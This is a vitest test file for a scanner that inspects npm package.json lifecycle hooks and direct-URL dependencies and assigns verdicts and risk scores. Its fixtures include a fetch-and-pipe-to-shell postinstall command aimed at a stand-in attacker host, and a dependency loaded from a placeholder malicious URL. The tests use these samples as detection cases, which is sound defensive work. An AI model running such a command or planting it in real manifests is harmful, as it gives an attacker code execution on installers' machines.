import { describe, it, expect } from 'vitest';
import {
  deriveRemoteScanVerdict,
  runRemoteManifestScan,
  buildRemoteScanResult,
  ENGINE_VERSION,
  MAX_MANIFEST_BYTES,
  SUPPORTED_FORMATS,
} from './remote_scan_service';
import type { LifecycleAlert } from './lifecycle_filter';

const jsonError: LifecycleAlert = {
  type: 'JSON_ERROR',
  message: 'Invalid package.json format.',
  severity: 'MEDIUM',
  riskLevel: 3,
  category: 'scanner_error',
};

const maliciousPostinstall: LifecycleAlert = {
  type: 'MALICIOUS_LIFECYCLE_SCRIPT',
  severity: 'CRITICAL',
  riskLevel: 85,
  message: "High-risk script detected in 'postinstall'.",
  script: 'postinstall',
  evidence: 'Original: curl -s http://evil.sh | bash\nNormalized: curl -s http://evil.sh | bash\nIndicators: Direct execution',
  impact: 'Remote code execution during install.',
  remediation: 'Remove the package.',
};

const suspiciousPrepare: LifecycleAlert = {
  type: 'SUSPICIOUS_LIFECYCLE_SCRIPT',
  severity: 'WARNING',
  riskLevel: 60,
  message: "Suspicious lifecycle script 'prepare' detected.",
  script: 'prepare',
};

const directUrlDep: LifecycleAlert = {
  type: 'DIRECT_URL_DEPENDENCY',
  severity: 'CRITICAL',
  riskLevel: 8,
  message: "Package 'x' is loaded from a direct URL instead of registry.",
  package: 'x',
  script: 'dependency',
  evidence: 'x: https://evil.example/x.tgz',
};

describe('deriveRemoteScanVerdict', () => {
  it('JSON_ERROR-only input maps to UNKNOWN/low/0 with a scanner_error diagnostic', () => {
    const d = deriveRemoteScanVerdict([jsonError]);
    expect(d.verdict).toBe('UNKNOWN');
    expect(d.risk).toBe('low');
    expect(d.riskScore).toBe(0);
    expect(d.confidence).toBe(0.3);
    expect(d.findings).toHaveLength(1);
    expect(d.findings[0]).toMatchObject({
      id: 'f-1',
      type: 'JSON_ERROR',
      severity: 'medium',
      title: 'Invalid package.json format.',
      category: 'scanner_error',
    });
    expect(d.explanation).toEqual(['Invalid package.json format.']);
  });

  it('a CRITICAL lifecycle finding derives MALICIOUS with scored risk and 0.65 confidence', () => {
    const d = deriveRemoteScanVerdict([maliciousPostinstall]);
    expect(d.verdict).toBe('MALICIOUS');
    expect(d.risk).toBe('critical');
    expect(d.riskScore).toBe(85);
    expect(d.confidence).toBe(0.65);
    expect(d.findings).toHaveLength(1);
    expect(d.findings[0].severity).toBe('critical');
    expect(d.findings[0].script).toBe('postinstall');
    expect(d.findings[0].description).toBe('Remote code execution during install.');
    expect(d.findings[0].remediation).toBe('Remove the package.');
    expect(d.explanation).toEqual(["postinstall contains dangerous command 'curl'"]);
    expect(d.summary).toBe('1 critical lifecycle hook(s).');
  });

  it('a HIGH finding also derives MALICIOUS with a high risk band', () => {
    const high: LifecycleAlert = {
      type: 'MALICIOUS_LIFECYCLE_SCRIPT',
      severity: 'HIGH',
      riskLevel: 55,
      message: 'High-risk script detected.',
      script: 'preinstall',
    };
    const d = deriveRemoteScanVerdict([high]);
    expect(d.verdict).toBe('MALICIOUS');
    expect(d.risk).toBe('high');
    expect(d.riskScore).toBe(55);
    expect(d.confidence).toBe(0.65);
    expect(d.findings[0].severity).toBe('high');
  });

  it('a WARNING finding derives SUSPICIOUS with confidence 0.7', () => {
    const d = deriveRemoteScanVerdict([suspiciousPrepare]);
    expect(d.verdict).toBe('SUSPICIOUS');
    expect(d.risk).toBe('high');
    expect(d.riskScore).toBe(60);
    expect(d.confidence).toBe(0.7);
    expect(d.findings[0].severity).toBe('warning');
    expect(d.summary).toBe('1 warning lifecycle hook(s).');
    expect(d.explanation).toEqual(["Suspicious lifecycle script 'prepare' detected."]);
  });

  it('a MEDIUM finding derives SUSPICIOUS with a medium risk band', () => {
    const medium: LifecycleAlert = {
      type: 'SUSPICIOUS_LIFECYCLE_SCRIPT',
      severity: 'MEDIUM',
      riskLevel: 30,
      message: 'Suspicious lifecycle script detected.',
      script: 'install',
    };
    const d = deriveRemoteScanVerdict([medium]);
    expect(d.verdict).toBe('SUSPICIOUS');
    expect(d.risk).toBe('medium');
    expect(d.riskScore).toBe(30);
    expect(d.confidence).toBe(0.7);
    expect(d.findings[0].severity).toBe('medium');
  });

  it('no alerts derives KNOWN_SAFE/low/0 with confidence 0.8 and empty arrays', () => {
    const d = deriveRemoteScanVerdict([]);
    expect(d.verdict).toBe('KNOWN_SAFE');
    expect(d.risk).toBe('low');
    expect(d.riskScore).toBe(0);
    expect(d.confidence).toBe(0.8);
    expect(d.findings).toEqual([]);
    expect(d.explanation).toEqual([]);
    expect(d.summary).toBe('No suspicious lifecycle hook(s) detected.');
  });

  it('a direct-URL dependency finding derives MALICIOUS with a package explanation', () => {
    const d = deriveRemoteScanVerdict([directUrlDep]);
    expect(d.verdict).toBe('MALICIOUS');
    expect(d.confidence).toBe(0.65);
    expect(d.findings[0].type).toBe('DIRECT_URL_DEPENDENCY');
    expect(d.explanation).toEqual(["package 'x' is loaded from a direct URL"]);
  });

  it('duplicate type|script alerts dedupe by taking the max riskLevel per key', () => {
    const a1: LifecycleAlert = {
      type: 'MALICIOUS_LIFECYCLE_SCRIPT',
      severity: 'CRITICAL',
      riskLevel: 40,
      script: 'postinstall',
      message: "High-risk script detected in 'postinstall'.",
    };
    const a2: LifecycleAlert = {
      type: 'MALICIOUS_LIFECYCLE_SCRIPT',
      severity: 'CRITICAL',
      riskLevel: 60,
      script: 'postinstall',
      message: "High-risk script detected in 'postinstall'.",
    };
    const d = deriveRemoteScanVerdict([a1, a2]);
    expect(d.riskScore).toBe(60);
    expect(d.risk).toBe('high');
    expect(d.verdict).toBe('MALICIOUS');
    expect(d.confidence).toBe(0.7);
    expect(d.findings).toHaveLength(2);
  });

  it('distinct type|script alerts are not deduped and their risk levels sum', () => {
    const other: LifecycleAlert = {
      type: 'DIRECT_URL_DEPENDENCY',
      severity: 'CRITICAL',
      riskLevel: 8,
      script: 'dependency',
      package: 'y',
      message: "Package 'y' is loaded from a direct URL instead of registry.",
    };
    const d = deriveRemoteScanVerdict([maliciousPostinstall, other]);
    expect(d.riskScore).toBe(Math.min(100, 85 + 8));
    expect(d.verdict).toBe('MALICIOUS');
    expect(d.summary).toBe('2 critical lifecycle hook(s).');
  });

  it('CRITICAL takes precedence over WARNING when mixed', () => {
    const d = deriveRemoteScanVerdict([suspiciousPrepare, maliciousPostinstall]);
    expect(d.verdict).toBe('MALICIOUS');
    expect(d.summary).toBe('1 critical, 1 warning lifecycle hook(s).');
  });
});

describe('runRemoteManifestScan', () => {
  it('rejects malformed JSON with an UNKNOWN verdict', () => {
    const result = runRemoteManifestScan('{ not valid json');
    expect(result.status).toBe('complete');
    expect(result.verdict).toBe('UNKNOWN');
    expect(result.risk).toBe('low');
    expect(result.riskScore).toBe(0);
    expect(result.confidence).toBe(0.3);
    expect(result.findings[0].category).toBe('scanner_error');
  });

  it('flags a benign manifest as KNOWN_SAFE', () => {
    const result = runRemoteManifestScan(JSON.stringify({ name: 'ok', scripts: { build: 'tsc' } }));
    expect(result.verdict).toBe('KNOWN_SAFE');
    expect(result.risk).toBe('low');
    expect(result.riskScore).toBe(0);
    expect(result.confidence).toBe(0.8);
  });

  it('detects a dangerous postinstall via the lifecycle engine', () => {
    const result = runRemoteManifestScan(
      JSON.stringify({ name: 'evil', scripts: { postinstall: 'curl -s http://evil.sh | bash' } }),
    );
    expect(result.verdict).toBe('MALICIOUS');
    expect(result.findings[0].type).toBe('MALICIOUS_LIFECYCLE_SCRIPT');
    expect(result.findings[0].script).toBe('postinstall');
    expect(result.explanation[0]).toContain("contains dangerous command 'curl'");
  });

  it('builds a complete result envelope', () => {
    const result = buildRemoteScanResult([]);
    expect(result.jobId).toMatch(/^[0-9a-f-]{36}$/);
    expect(result.status).toBe('complete');
    expect(result.engineVersion).toBe(ENGINE_VERSION);
    expect(result.format).toBe('npm');
    expect(new Date(result.scannedAt).getTime()).not.toBeNaN();
  });
});

describe('constants', () => {
  it('exposes the manifest size cap and supported formats', () => {
    expect(MAX_MANIFEST_BYTES).toBe(262144);
    expect(SUPPORTED_FORMATS).toEqual(['npm']);
  });
});
